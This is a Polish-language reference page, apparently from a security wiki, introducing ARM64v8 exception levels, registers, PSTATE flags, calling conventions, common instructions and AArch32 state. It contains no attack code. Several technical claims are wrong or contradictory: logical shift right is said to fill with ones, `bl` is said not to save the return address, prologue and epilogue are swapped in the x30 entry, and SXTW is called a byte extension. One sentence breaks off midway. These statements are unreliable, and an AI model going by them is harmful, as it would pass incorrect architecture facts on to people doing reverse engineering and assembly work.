# <span class="translation-source-anchor" id="introduction-to-arm64v8"></span>Wprowadzenie do ARM64v8

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="exception-levels---el-arm64v8"></span>**Poziomy wyjątków - EL (ARM64v8)**

W architekturze Armv8 poziomy wyjątków (EL) określają uprawnienia i środowisko wykonywania. Architektura definiuje cztery poziomy, od EL0 do EL3, choć konkretny system nie musi wykorzystywać każdego z nich w sposób przedstawiony w ogólnym przykładzie. <sup>[[5]](#references)</sup>

1. **EL0 - Tryb użytkownika**:
   - Jest to poziom o najniższych uprawnieniach, używany do wykonywania zwykłego kodu aplikacji.
   - Aplikacje działające na poziomie EL0 są odizolowane od siebie nawzajem i od oprogramowania systemowego, co zwiększa bezpieczeństwo i stabilność.
2. **EL1 - Tryb jądra systemu operacyjnego**:
   - Na tym poziomie działa większość jąder systemów operacyjnych.
   - EL1 ma większe uprawnienia niż EL0 i może uzyskiwać dostęp do zasobów systemowych, choć podlega pewnym ograniczeniom zapewniającym integralność systemu. Przejście z EL0 do EL1 następuje za pomocą instrukcji SVC.
3. **EL2 - Tryb hiperwizora**:
   - Ten poziom służy do wirtualizacji. Hiperwizor działający na poziomie EL2 może zarządzać wieloma systemami operacyjnymi (z których każdy działa na własnym poziomie EL1) uruchomionymi na tym samym sprzęcie fizycznym.
   - EL2 zapewnia mechanizmy izolowania i kontrolowania środowisk zwirtualizowanych.
   - Aplikacje do obsługi maszyn wirtualnych, takie jak Parallels, mogą więc używać `hypervisor.framework` do komunikacji z EL2 i uruchamiania maszyn wirtualnych bez potrzeby stosowania rozszerzeń jądra.
   - Do przejścia z EL1 do EL2 używana jest instrukcja `HVC`.
4. **EL3 - Tryb monitora bezpieczeństwa**:
   - Jest to poziom o najwyższych uprawnieniach, często używany do bezpiecznego uruchamiania oraz w zaufanych środowiskach wykonawczych.
   - EL3 może zarządzać dostępem między stanami bezpiecznym i niezabezpieczonym oraz go kontrolować (na przykład w przypadku bezpiecznego uruchamiania, zaufanego systemu operacyjnego itd.).
   - Gdy taki interfejs jest zaimplementowany, oprogramowanie żąda przejścia do monitora bezpieczeństwa za pomocą instrukcji `SMC` (Secure Monitor Call).
   - Starsze materiały dotyczące bezpieczeństwa platform Apple często omawiały **Kernel Patch Protection (KPP)** w powiązaniu z egzekwowaniem zabezpieczeń na uprzywilejowanym poziomie monitora. To przydatny kontekst historyczny, ale ogólne twierdzenia, że Apple nie korzysta już z EL3 albo że każda platforma Apple implementuje KPP na poziomie EL3, nie odnoszą się do wszystkich generacji. Aktualna dokumentacja Apple opisuje zamiast tego zabezpieczenia takie jak Kernel Integrity Protection, System Coprocessor Integrity Protection, SPTM i TXM; należy sprawdzić analizowany SoC oraz wersję systemu operacyjnego. <sup>[[6]](#references)</sup>

Wykorzystanie tych poziomów umożliwia uporządkowane i bezpieczne zarządzanie różnymi aspektami systemu, od aplikacji użytkownika po oprogramowanie systemowe o najwyższych uprawnieniach. Podejście ARMv8 do poziomów uprawnień pomaga skutecznie izolować różne komponenty systemu, zwiększając w ten sposób jego bezpieczeństwo i odporność.

## <span class="translation-source-anchor" id="registers-arm64v8"></span>**Rejestry (ARM64v8)**

ARM64 ma **31 rejestrów ogólnego przeznaczenia**, oznaczonych od `x0` do `x30`. Każdy może przechowywać wartość **64-bitową** (8-bajtową). W operacjach 32-bitowych te same rejestry są oznaczane od `w0` do `w30`. <sup>[[5]](#references)</sup>

1. **`x0`** do **`x7`** - Są zwykle używane jako rejestry robocze oraz do przekazywania parametrów podprogramom.
   - **`x0`** przenosi także wartość zwracaną przez funkcję.
2. **`x8`** - W jądrze Linuksa `x8` służy do przechowywania numeru wywołania systemowego dla instrukcji `svc`. **W macOS używany jest do tego x16!**
3. **`x9`** do **`x15`** - Kolejne rejestry tymczasowe, często używane do przechowywania zmiennych lokalnych.
4. **`x16`** i **`x17`** - **Rejestry wywołań wewnątrzproceduralnych**. Rejestry tymczasowe dla wartości natychmiastowych. Są także używane do pośrednich wywołań funkcji i stubów PLT (Procedure Linkage Table).
   - **`x16`** służy jako **numer wywołania systemowego** dla instrukcji **`svc`** w **macOS**.
5. **`x18`** - **Rejestr platformowy**. Może być używany jako rejestr ogólnego przeznaczenia, ale na niektórych platformach jest zarezerwowany do zastosowań specyficznych dla platformy: jako wskaźnik do bloku środowiska bieżącego wątku w Windows albo do struktury **aktualnie wykonywanego zadania w jądrze Linuksa**.
6. **`x19`** do **`x28`** - Są to rejestry zachowywane przez funkcję wywoływaną. Funkcja musi zachować ich wartości na potrzeby funkcji wywołującej, dlatego są zapisywane na stosie i przywracane przed powrotem do niej.
7. **`x29`** - **Wskaźnik ramki** służący do śledzenia ramki stosu. Gdy w wyniku wywołania funkcji tworzona jest nowa ramka stosu, rejestr **`x29`** jest **zapisywany na stosie**, a adres **nowego** wskaźnika ramki (adres **`sp`**) jest **zapisywany w tym rejestrze**.
   - Ten rejestr może również służyć jako **rejestr ogólnego przeznaczenia**, choć zwykle jest używany jako punkt odniesienia dla **zmiennych lokalnych**.
8. **`x30`** lub **`lr`**- **Rejestr łącza** . Przechowuje **adres powrotu**, gdy wykonywana jest instrukcja `BL` (Branch with Link) lub `BLR` (Branch with Link to Register), poprzez zapisanie w nim wartości **`pc`**.
   - Może być też używany jak każdy inny rejestr.
   - Jeśli bieżąca funkcja ma wywołać nową funkcję, a tym samym nadpisać `lr`, na początku zapisze jego wartość na stosie; jest to epilog (`stp x29, x30 , [sp, #-48]; mov x29, sp` -> zapisz `fp` i `lr`, utwórz miejsce i uzyskaj nowy `fp`), a na końcu ją przywróci; jest to prolog (`ldp x29, x30, [sp], #48; ret` -> przywróć `fp` i `lr`, a następnie wróć).
9. **`sp`** - **Wskaźnik stosu**, używany do śledzenia wierzchołka stosu.
   - Wartość **`sp`** powinna zawsze zachowywać co najmniej **wyrównanie do słowa poczwórnego**, w przeciwnym razie może wystąpić wyjątek związany z wyrównaniem.
10. **`pc`** - **Licznik programu**, wskazujący następną instrukcję. Ten rejestr może być aktualizowany wyłącznie przez wygenerowanie wyjątku, powrót z wyjątku lub skok. Jedyne zwykłe instrukcje, które mogą odczytywać ten rejestr, to instrukcje skoku z łączem (BL, BLR), zapisujące adres **`pc`** w **`lr`** (rejestrze łącza).
11. **`xzr`** - **Rejestr zerowy**. W swojej **32**-bitowej postaci nazywany również **`wzr`**. Pozwala łatwo uzyskać wartość zero (częsta operacja) lub wykonywać porównania za pomocą **`subs`**, na przykład **`subs XZR, Xn, #10`**, bez zapisywania wyniku w jakimkolwiek miejscu (do **`xzr`**).

Rejestry **`Wn`** są **32-bitową** wersją rejestrów **`Xn`**.

> [!TIP]
> Rejestry od X0 do X18 są ulotne, co oznacza, że ich wartości mogą się zmieniać wskutek wywołań funkcji i przerwań. Natomiast rejestry od X19 do X28 są nieulotne, co oznacza, że ich wartości muszą być zachowywane między wywołaniami funkcji („callee saved”).

### <span class="translation-source-anchor" id="simd-and-floating-point-registers"></span>Rejestry SIMD i zmiennoprzecinkowe

Ponadto istnieją **32 dodatkowe rejestry o długości 128 bitów**, które mogą być używane w zoptymalizowanych operacjach na wielu danych wykonywanych jedną instrukcją (SIMD) oraz w arytmetyce zmiennoprzecinkowej. Nazywa się je rejestrami Vn, choć mogą także działać w trybie **64**-bitowym, **32**-bitowym, **16**-bitowym i **8**-bitowym; wówczas noszą nazwy **`Qn`**, **`Dn`**, **`Sn`**, **`Hn`** i **`Bn`**.

### <span class="translation-source-anchor" id="system-registers"></span>Rejestry systemowe

**Istnieją setki rejestrów systemowych**, nazywanych także rejestrami specjalnego przeznaczenia (SPR), które służą do **monitorowania** i **kontrolowania** zachowania **procesorów**.\
Można je odczytywać lub ustawiać wyłącznie za pomocą specjalnych instrukcji **`mrs`** i **`msr`**.

Podczas inżynierii wstecznej często spotyka się specjalne rejestry **`TPIDR_EL0`** i **`TPIDDR_EL0`**. Sufiks `EL0` wskazuje **najniższy poziom wyjątku**, z którego można uzyskać dostęp do rejestru (w tym przypadku EL0 jest zwykłym poziomem wyjątku (uprawnień), na którym działają zwykłe programy).\
Rejestry te są często używane do przechowywania **adresu bazowego obszaru pamięci lokalnej wątku**. Zwykle pierwszy z nich może być odczytywany i zapisywany przez programy działające na poziomie EL0, natomiast drugi może być odczytywany z EL0 i zapisywany z EL1 (na przykład przez jądro).

- `mrs x0, TPIDR_EL0 ; Read TPIDR_EL0 into x0`
- `msr TPIDR_EL0, X0 ; Write x0 into TPIDR_EL0`

### **PSTATE**

**PSTATE** zawiera pola stanu procesora. Gdy wystąpi wyjątek, odpowiedni stan jest zapisywany w **`SPSR_ELx`**; `x` wskazuje poziom wyjątku obsługujący ten wyjątek, dzięki czemu stan można przywrócić po powrocie.\
Oto dostępne pola:

<figure><img src="../../../images/image (1196).png" alt=""><figcaption></figcaption></figure>

- Flagi warunków **`N`**, **`Z`**, **`C`** i **`V`**:
  - **`N`** oznacza, że operacja dała wynik ujemny.
  - **`Z`** oznacza, że operacja dała wynik równy zero.
  - **`C`** oznacza, że podczas operacji wystąpiło przeniesienie.
  - **`V`** oznacza, że operacja spowodowała przepełnienie ze znakiem:
    - Suma dwóch liczb dodatnich daje wynik ujemny.
    - Suma dwóch liczb ujemnych daje wynik dodatni.
    - Przy odejmowaniu duża liczba ujemna jest odejmowana od mniejszej liczby dodatniej (lub odwrotnie), a wyniku nie można przedstawić przy danej liczbie bitów.
    - Oczywiście procesor nie wie, czy operacja dotyczy liczb ze znakiem, dlatego podczas operacji sprawdza C i V oraz sygnalizuje wystąpienie przeniesienia odpowiednio dla liczb ze znakiem lub bez znaku.

> [!WARNING]
> Nie wszystkie instrukcje aktualizują te flagi. Robią to niektóre z nich, na przykład **`CMP`** lub **`TST`**, a także inne z sufiksem s, takie jak **`ADDS`**.

- Bieżąca **flaga szerokości rejestrów (`nRW`)**: Jeśli flaga ma wartość 0, po wznowieniu program będzie działać w stanie wykonywania AArch64.
- Bieżący **poziom wyjątku** (**`EL`**): Zwykły program działający na poziomie EL0 będzie miał wartość 0.
- Flaga **wykonywania krokowego** (**`SS`**): Debuggery używają jej do wykonywania krokowego, ustawiając flagę SS na 1 wewnątrz **`SPSR_ELx`** za pośrednictwem wyjątku. Program wykona jeden krok i zgłosi wyjątek wykonania krokowego.
- Flaga stanu **niedozwolonego wyjątku** (**`IL`**): Służy do oznaczania nieprawidłowego przejścia między poziomami wyjątków wykonanego przez uprzywilejowane oprogramowanie; flaga przyjmuje wtedy wartość 1, a procesor wyzwala wyjątek niedozwolonego stanu.
- Flagi **`DAIF`**: Pozwalają uprzywilejowanemu programowi selektywnie maskować określone wyjątki zewnętrzne.
  - Jeśli **`A`** ma wartość 1, oznacza to, że wyzwalane będą **przerwania asynchroniczne**. Flaga **`I`** konfiguruje reakcję na zewnętrzne sprzętowe **żądania przerwań** (IRQ), a F odnosi się do **żądań szybkich przerwań** (FIR).
- Flagi **wyboru wskaźnika stosu** (**`SPS`**): Uprzywilejowane programy działające na poziomie EL1 lub wyższym mogą przełączać się między własnym rejestrem wskaźnika stosu a rejestrem trybu użytkownika (np. między `SP_EL1` a `EL0`). Przełączenie odbywa się przez zapis do specjalnego rejestru **`SPSel`**. Nie można tego zrobić z poziomu EL0.

## <span class="translation-source-anchor" id="calling-convention-arm64v8"></span>**Konwencja wywołań (ARM64v8)**

Konwencja wywołań ARM64 określa, że **pierwszych osiem parametrów** funkcji jest przekazywanych w rejestrach **`x0` do `x7`**. **Dodatkowe** parametry są przekazywane na **stosie**. Wartość **zwracana** jest przekazywana w rejestrze **`x0`**, a także w **`x1`**, **jeśli ma długość 128 bitów**. Rejestry od **`x19`** do **`x30`** oraz **`sp`** muszą być **zachowane** podczas wywołań funkcji.

Podczas analizy funkcji w asemblerze należy szukać **prologu i epilogu funkcji**. **Prolog** zwykle obejmuje **zapisanie wskaźnika ramki (`x29`)**, **ustawienie** **nowego wskaźnika ramki** oraz **przydzielenie miejsca na stosie**. **Epilog** zwykle obejmuje **przywrócenie zapisanego wskaźnika ramki** i **powrót** z funkcji.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Konwencja wywołań w Swift

Swift ma własną **konwencję wywołań**, opisaną pod adresem [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64)

## <span class="translation-source-anchor" id="common-instructions-arm64v8"></span>**Typowe instrukcje (ARM64v8)**

Instrukcje ARM64 mają zwykle **postać `opcode dst, src1, src2`**, gdzie **`opcode`** to **operacja**, która ma zostać wykonana (na przykład `add`, `sub`, `mov` itd.), **`dst`** to rejestr **docelowy**, w którym zostanie zapisany wynik, a **`src1`** i **`src2`** to rejestry **źródłowe**. Zamiast rejestrów źródłowych można także używać wartości natychmiastowych.

- **`mov`**: **Przenieś** wartość z jednego **rejestru** do drugiego.
  - Przykład: `mov x0, x1` — Przenosi wartość z `x1` do `x0`.
- **`ldr`**: **Wczytaj** wartość z **pamięci** do **rejestru**.
  - Przykład: `ldr x0, [x1]` — Wczytuje wartość z komórki pamięci wskazywanej przez `x1` do `x0`.
  - **Tryb z przesunięciem**: Wskazane jest przesunięcie wpływające na wskaźnik źródłowy, na przykład:
    - `ldr x2, [x1, #8]`, wczytuje do x2 wartość spod adresu x1 + 8
    - `ldr x2, [x0, x1, lsl #2]`, wczytuje do x2 obiekt z tablicy x0, z pozycji x1 (indeks) \* 4
  - **Tryb z indeksowaniem wstępnym**: Wykonuje obliczenia na adresie źródłowym, pobiera wynik, a także zapisuje nowy adres źródłowy w rejestrze zawierającym ten adres.
    - `ldr x2, [x1, #8]!`, wczytuje `x1 + 8` do `x2` i zapisuje w x1 wynik `x1 + 8`
    - `str lr, [sp, #-4]!`, zapisuje rejestr łącza pod adresem sp i aktualizuje rejestr sp
  - **Tryb z indeksowaniem końcowym**: Jest podobny do poprzedniego, ale najpierw następuje dostęp do adresu pamięci, a dopiero potem obliczane i zapisywane jest przesunięcie.
    - `ldr x0, [x1], #8`, wczytuje `x1` do `x0` i aktualizuje x1 o `x1 + 8`
  - **Adresowanie względem PC**: W tym przypadku adres, spod którego należy wczytać wartość, jest obliczany względem rejestru PC
    - `ldr x1, =_start`, wczytuje do x1 adres początku symbolu `_start`, obliczony względem bieżącej wartości PC.
- **`str`**: **Zapisz** wartość z **rejestru** w **pamięci**.
  - Przykład: `str x0, [x1]` — Zapisuje wartość z `x0` w komórce pamięci wskazywanej przez `x1`.
- **`ldp`**: **Wczytaj parę rejestrów**. Ta instrukcja **wczytuje dwa rejestry** z **kolejnych komórek pamięci**. Adres pamięci zwykle powstaje przez dodanie przesunięcia do wartości w innym rejestrze.
  - Przykład: `ldp x0, x1, [x2]` — Wczytuje `x0` i `x1` z komórek pamięci pod adresami odpowiednio `x2` i `x2 + 8`.
- **`stp`**: **Zapisz parę rejestrów**. Ta instrukcja **zapisuje dwa rejestry** w **kolejnych komórkach pamięci**. Adres pamięci zwykle powstaje przez dodanie przesunięcia do wartości w innym rejestrze.
  - Przykład: `stp x0, x1, [sp]` — Zapisuje `x0` i `x1` w komórkach pamięci pod adresami odpowiednio `sp` i `sp + 8`.
  - `stp x0, x1, [sp, #16]!` — Zapisuje `x0` i `x1` w komórkach pamięci pod adresami odpowiednio `sp+16` i `sp + 24`, a także aktualizuje `sp` o `sp+16`.
- **`add`**: **Dodaj** wartości dwóch rejestrów i zapisz wynik w rejestrze.
  - Składnia: add(s) Xn1, Xn2, Xn3 | #imm, \[shift #N | RRX]
    - Xn1 -> Rejestr docelowy
    - Xn2 -> Operand 1
    - Xn3 | #imm -> Operand 2 (rejestr lub wartość bezpośrednia)
    - \[shift #N | RRX] -> Wykonaj przesunięcie lub wywołaj RRX
  - Przykład: `add x0, x1, x2` — Dodaje wartości z `x1` i `x2` i zapisuje wynik w `x0`.
  - `add x5, x5, #1, lsl #12` — Daje 4096 (jedynka przesunięta 12 razy) -> 1 0000 0000 0000 0000
  - **`adds`** Wykonuje `add` i aktualizuje flagi
- **`sub`**: **Odejmij** wartości dwóch rejestrów i zapisz wynik w rejestrze.
  - Sprawdź **składnię** **`add`**.
  - Przykład: `sub x0, x1, x2` — Odejmuje wartość z `x2` od `x1` i zapisuje wynik w `x0`.
  - **`subs`** Działa jak sub, ale aktualizuje flagę
- **`mul`**: **Pomnóż** wartości **dwóch rejestrów** i zapisz wynik w rejestrze.
  - Przykład: `mul x0, x1, x2` — Mnoży wartości z `x1` i `x2` i zapisuje wynik w `x0`.
- **`div`**: **Podziel** wartość jednego rejestru przez wartość drugiego i zapisz wynik w rejestrze.
  - Przykład: `div x0, x1, x2` — Dzieli wartość z `x1` przez `x2` i zapisuje wynik w `x0`.
- **`lsl`**, **`lsr`**, **`asr`**, **`ror`, `rrx`**:
  - **Logiczne przesunięcie w lewo**: Dodaje zera na końcu, przesuwając pozostałe bity do przodu (mnożenie przez 2 n razy)
  - **Logiczne przesunięcie w prawo**: Dodaje jedynki na początku, przesuwając pozostałe bity wstecz (dzielenie przez 2 n razy w przypadku liczby bez znaku)
  - **Arytmetyczne przesunięcie w prawo**: Działa jak **`lsr`**, ale jeśli najbardziej znaczący bit ma wartość 1, zamiast zer **dodawane są jedynki** (dzielenie przez 2 n razy w przypadku liczby ze znakiem)
  - **Rotacja w prawo**: Działa jak **`lsr`**, ale bity usunięte z prawej strony są dołączane z lewej
  - **Rotacja w prawo z rozszerzeniem**: Działa jak **`ror`**, ale flaga przeniesienia pełni rolę „najbardziej znaczącego bitu”. Flaga przeniesienia trafia więc na bit 31, a usunięty bit — do flagi przeniesienia.
- **`bfm`**: **Przenoszenie pola bitowego**; te operacje **kopiują bity `0...n`** z wartości i umieszczają je na pozycjach **`m..m+n`**. Wartość **`#s`** określa pozycję **najbardziej lewego bitu**, a **`#r`** — **wielkość rotacji w prawo**.
  - Przenoszenie pola bitowego: `BFM Xd, Xn, #r`
  - Przenoszenie pola bitowego ze znakiem: `SBFM Xd, Xn, #r, #s`
  - Przenoszenie pola bitowego bez znaku: `UBFM Xd, Xn, #r, #s`
- **Wyodrębnianie i wstawianie pola bitowego:** Kopiuje pole bitowe z jednego rejestru do drugiego.
  - **`BFI X1, X2, #3, #4`** Wstawia 4 bity z X2 od 3. bitu X1
  - **`BFXIL X1, X2, #3, #4`** Wyodrębnia z X2 cztery bity, zaczynając od 3. bitu, i kopiuje je do X1
  - **`SBFIZ X1, X2, #3, #4`** Rozszerza 4 bity z X2 z zachowaniem znaku i wstawia je do X1, zaczynając od pozycji bitowej 3, zerując bity po prawej stronie
  - **`SBFX X1, X2, #3, #4`** Wyodrębnia 4 bity z X2, zaczynając od bitu 3, rozszerza je z zachowaniem znaku i umieszcza wynik w X1
  - **`UBFIZ X1, X2, #3, #4`** Rozszerza 4 bity z X2 zerami i wstawia je do X1, zaczynając od pozycji bitowej 3, zerując bity po prawej stronie
  - **`UBFX X1, X2, #3, #4`** Wyodrębnia 4 bity z X2, zaczynając od bitu 3, i umieszcza wynik rozszerzony zerami w X1.
- **Rozszerzenie znaku do X:** Rozszerza znak wartości (lub dodaje same zera w wersji bez znaku), aby można było wykonywać na niej operacje:
  - **`SXTB X1, W2`** Rozszerza znak bajtu **z W2 do X1** (`W2` jest połową `X2`), aby wypełnić 64 bity
  - **`SXTH X1, W2`** Rozszerza znak liczby 16-bitowej **z W2 do X1**, aby wypełnić 64 bity
  - **`SXTW X1, W2`** Rozszerza znak bajtu **z W2 do X1**, aby wypełnić 64 bity
  - **`UXTB X1, W2`** Dodaje zera (bez znaku) do bajtu **z W2 do X1**, aby wypełnić 64 bity
- **`extr`:** Wyodrębnia bity z określonej **pary połączonych rejestrów**.
  - Przykład: `EXTR W3, W2, W1, #3` **Łączy W1+W2**, pobiera bity **od bitu 3 w W2 do bitu 3 w W1** i zapisuje je w W3.
- **`cmp`**: **Porównaj** dwa rejestry i ustaw flagi warunkowe. To **alias `subs`**, w którym rejestrem docelowym jest rejestr zerowy. Przydatne do sprawdzenia, czy `m == n`.
  - Obsługuje **taką samą składnię jak `subs`**
  - Przykład: `cmp x0, x1` — Porównuje wartości z `x0` i `x1` oraz odpowiednio ustawia flagi warunkowe.
- **`cmn`**: **Porównaj z zanegowanym** operandem. W tym przypadku jest to **alias `adds`** i obsługuje taką samą składnię. Przydatne do sprawdzenia, czy `m == -n`.
- **`ccmp`**: Porównanie warunkowe wykonywane tylko wtedy, gdy poprzednie porównanie dało wynik prawdziwy; ustawia określone bity nzcv.
  - `cmp x1, x2; ccmp x3, x4, 0, NE; blt _func` -> jeśli x1 != x2 i x3 < x4, skocz do func
    - Wynika to z tego, że **`ccmp`** zostanie wykonane tylko wtedy, gdy **poprzednie `cmp` było `NE`**; w przeciwnym razie bity `nzcv` zostaną ustawione na 0 (co nie spełni warunku porównania `blt`).
    - Można też użyć `ccmn` (działa tak samo, ale z negacją, podobnie jak `cmp` w porównaniu z `cmn`).
- **`tst`**: Sprawdza, czy którakolwiek para odpowiadających sobie bitów porównywanych wartości ma wartość 1 (działa jak ANDS, ale nigdzie nie zapisuje wyniku). Przydaje się do sprawdzenia rejestru względem wartości i ustalenia, czy którykolwiek z bitów rejestru wskazanych przez tę wartość ma wartość 1.
  - Przykład: `tst X1, #7` Sprawdza, czy którykolwiek z 3 ostatnich bitów X1 ma wartość 1
- **`teq`**: Operacja XOR, której wynik jest odrzucany
- **`b`**: Skok bezwarunkowy
  - Przykład: `b myFunction`
  - Pamiętaj, że nie zapisze to adresu powrotu w rejestrze łącza (nie nadaje się do wywołań podprogramów, które muszą wrócić)
- **`bl`**: **Skok** z zapisem adresu powrotu, używany do **wywołania** **podprogramu**. Zapisuje **adres powrotu w `x30`**.
  - Przykład: `bl myFunction` — Wywołuje funkcję `myFunction` i zapisuje adres powrotu w `x30`.
  - Pamiętaj, że nie zapisze to adresu powrotu w rejestrze łącza (nie nadaje się do wywołań podprogramów, które muszą wrócić)
- **`blr`**: **Skok** z zapisem adresu powrotu do adresu w rejestrze, używany do **wywołania** **podprogramu**, którego adres docelowy jest **określony** w **rejestrze**. Zapisuje adres powrotu w `x30`. (To jest
  - Przykład: `blr x1` — Wywołuje funkcję, której adres znajduje się w `x1`, i zapisuje adres powrotu w `x30`.
- **`ret`**: **Powrót** z **podprogramu**, zwykle z użyciem adresu w **`x30`**.
  - Przykład: `ret` — Wraca z bieżącego podprogramu, używając adresu powrotu w `x30`.
- **`b.<cond>`**: Skoki warunkowe
  - **`b.eq`**: **Skok, jeśli wartości są równe**, na podstawie wcześniejszej instrukcji `cmp`.
    - Przykład: `b.eq label` — Jeśli wcześniejsza instrukcja `cmp` wykazała równość dwóch wartości, następuje skok do `label`.
  - **`b.ne`**: **Skok, jeśli wartości nie są równe**. Ta instrukcja sprawdza flagi warunkowe (ustawione przez wcześniejszą instrukcję porównania) i jeśli porównywane wartości nie były równe, wykonuje skok do etykiety lub adresu.
    - Przykład: Po instrukcji `cmp x0, x1`, `b.ne label` — Jeśli wartości w `x0` i `x1` nie były równe, następuje skok do `label`.
- **`cbz`**: **Porównaj z zerem i wykonaj skok**. Ta instrukcja porównuje wartość rejestru z zerem i jeśli są równe, wykonuje skok do etykiety lub adresu.
  - Przykład: `cbz x0, label` — Jeśli wartość w `x0` wynosi zero, następuje skok do `label`.
- **`cbnz`**: **Porównaj z zerem i wykonaj skok, jeśli wartość jest niezerowa**. Ta instrukcja porównuje wartość rejestru z zerem i jeśli nie są równe, wykonuje skok do etykiety lub adresu.
  - Przykład: `cbnz x0, label` — Jeśli wartość w `x0` jest niezerowa, następuje skok do `label`.
- **`tbnz`**: Sprawdź bit i wykonaj skok, jeśli jest niezerowy
  - Przykład: `tbnz x0, #8, label`
- **`tbz`**: Sprawdź bit i wykonaj skok, jeśli jest zerowy
  - Przykład: `tbz x0, #8, label`
- **Operacje wyboru warunkowego**: Są to operacje, których działanie zależy od bitów warunkowych.
  - `csel Xd, Xn, Xm, cond` -> `csel X0, X1, X2, EQ` -> Jeśli warunek jest spełniony, X0 = X1; jeśli nie, X0 = X2
  - `csinc Xd, Xn, Xm, cond` -> Jeśli warunek jest spełniony, Xd = Xn; jeśli nie, Xd = Xm + 1
  - `cinc Xd, Xn, cond` -> Jeśli warunek jest spełniony, Xd = Xn + 1; jeśli nie, Xd = Xn
  - `csinv Xd, Xn, Xm, cond` -> Jeśli warunek jest spełniony, Xd = Xn; jeśli nie, Xd = NOT(Xm)
  - `cinv Xd, Xn, cond` -> Jeśli warunek jest spełniony, Xd = NOT(Xn); jeśli nie, Xd = Xn
  - `csneg Xd, Xn, Xm, cond` -> Jeśli warunek jest spełniony, Xd = Xn; jeśli nie, Xd = - Xm
  - `cneg Xd, Xn, cond` -> Jeśli warunek jest spełniony, Xd = - Xn; jeśli nie, Xd = Xn
  - `cset Xd, Xn, Xm, cond` -> Jeśli warunek jest spełniony, Xd = 1; jeśli nie, Xd = 0
  - `csetm Xd, Xn, Xm, cond` -> Jeśli warunek jest spełniony, Xd = \<same jedynki>; jeśli nie, Xd = 0
- **`adrp`**: Oblicz **adres strony symbolu** i zapisz go w rejestrze.
  - Przykład: `adrp x0, symbol` — Oblicza adres strony `symbol` i zapisuje go w `x0`.
- **`ldrsw`**: **Wczytaj** z pamięci **32-bitową** wartość ze znakiem i **rozszerz ją z zachowaniem znaku do 64** bitów. Jest to używane w typowych przypadkach instrukcji SWITCH.
  - Przykład: `ldrsw x0, [x1]` — Wczytuje 32-bitową wartość ze znakiem z komórki pamięci wskazywanej przez `x1`, rozszerza ją z zachowaniem znaku do 64 bitów i zapisuje w `x0`.
- **`stur`**: **Zapisz wartość rejestru w komórce pamięci**, używając przesunięcia względem wartości w innym rejestrze.
  - Przykład: `stur x0, [x1, #4]` — Zapisuje wartość z `x0` pod adresem pamięci o 4 bajty większym od adresu znajdującego się obecnie w `x1`.
- **`svc`** : Wykonaj **wywołanie systemowe**. Skrót oznacza „Supervisor Call”. Gdy procesor wykonuje tę instrukcję, **przełącza się z trybu użytkownika do trybu jądra** i przechodzi do określonego miejsca w pamięci, w którym znajduje się **kod jądra obsługujący wywołania systemowe**.

  - Przykład:

    ```armasm
    mov x8, 93  ; Load the system call number for exit (93) into register x8.
    mov x0, 0   ; Load the exit status code (0) into register x0.
    svc 0       ; Make the system call.
    ```

### <span class="translation-source-anchor" id="function-prologue"></span>**Prolog funkcji**

1. **Zapisz rejestr łącza i wskaźnik ramki na stosie**:

```armasm
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer
```

2. **Ustaw nowy wskaźnik ramki**: `mov x29, sp` (ustawia nowy wskaźnik ramki dla bieżącej funkcji)
3. **Zarezerwuj miejsce na stosie dla zmiennych lokalnych** (jeśli jest potrzebne): `sub sp, sp, <size>` (gdzie `<size>` oznacza wymaganą liczbę bajtów)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Epilog funkcji**

1. **Zwolnij miejsce zajmowane przez zmienne lokalne (jeśli zostało zarezerwowane)**: `add sp, sp, <size>`
2. **Przywróć rejestr powrotu i wskaźnik ramki**:

```armasm
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer
```

3. **Powrót**: `ret` (przekazuje sterowanie z powrotem do funkcji wywołującej, używając adresu z rejestru łącza)

## <span class="translation-source-anchor" id="arm-common-memory-protections"></span>Typowe mechanizmy ochrony pamięci w ARM

{{#ref}}
../../../binary-exploitation/ios-exploiting/README.md
{{#endref}}

## <span class="translation-source-anchor" id="aarch32-execution-state"></span>Stan wykonywania AARCH32

Armv8-A obsługuje wykonywanie programów 32-bitowych. **AArch32** może działać w jednym z **dwóch zestawów instrukcji**: **`A32`** i **`T32`**, a przełączanie między nimi odbywa się za pomocą **`interworking`**.\
**Uprzywilejowane** programy 64-bitowe mogą zaplanować **wykonanie programów 32-bitowych** przez przejście na niższy poziom wyjątków, na którym działa kod 32-bitowy.\
Należy pamiętać, że przejście z trybu 64-bitowego do 32-bitowego wiąże się z obniżeniem poziomu wyjątków (na przykład gdy program 64-bitowy w EL1 uruchamia program w EL0). Odbywa się to przez ustawienie **bitu 4** rejestru specjalnego **`SPSR_ELx`** **na 1**, gdy wątek procesu `AArch32` jest gotowy do wykonania, a pozostała część `SPSR_ELx` przechowuje CPSR programu **`AArch32`**. Następnie proces uprzywilejowany wykonuje instrukcję **`ERET`**, dzięki czemu procesor przechodzi do **`AArch32`**, wchodząc w tryb A32 lub T32 zależnie od CPSR.

Przełączenie **`interworking`** odbywa się przy użyciu bitów J i T rejestru CPSR. `J=0` i `T=0` oznaczają **`A32`**, natomiast `J=0` i `T=1` oznaczają **T32**. W praktyce sprowadza się to do ustawienia **najmłodszego bitu na 1**, aby wskazać, że zestawem instrukcji jest T32.\
Bit ten jest ustawiany podczas wykonywania **instrukcji skoku między zestawami instrukcji,** ale można go również ustawić bezpośrednio za pomocą innych instrukcji, gdy rejestr PC jest rejestrem docelowym. Przykład:

Kolejny przykład:

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### <span class="translation-source-anchor" id="registers"></span>Rejestry

Istnieje 16 rejestrów 32-bitowych (r0-r15). **Od r0 do r14** można ich używać do **dowolnej operacji**, jednak niektóre z nich są zwykle zarezerwowane:

- **`r15`**: Licznik rozkazów (zawsze). Zawiera adres następnej instrukcji. W A32: current + 8, w T32: current + 4.
- **`r11`**: Wskaźnik ramki
- **`r12`**: Rejestr wywołań wewnątrzproceduralnych
- **`r13`**: Wskaźnik stosu (pamiętaj, że stos jest zawsze wyrównany do 16 bajtów)
- **`r14`**: Rejestr łącza
